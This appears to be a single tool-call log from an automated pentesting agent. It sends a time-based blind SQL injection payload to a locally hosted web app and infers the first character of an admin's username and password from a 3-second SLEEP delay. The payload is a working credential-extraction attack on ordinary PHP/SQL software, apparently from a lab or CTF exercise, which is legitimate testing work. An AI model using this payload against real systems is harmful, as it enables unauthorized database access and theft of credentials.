# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则ASCII\u003e112(p), 否则\u003c=112","directly_call_identifier":"sqli_time_blind_extract_char1_ascii_gt112","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),1,1))\u003e112,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"identifier":"sqli_time_blind_extract_char1_ascii_gt112","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

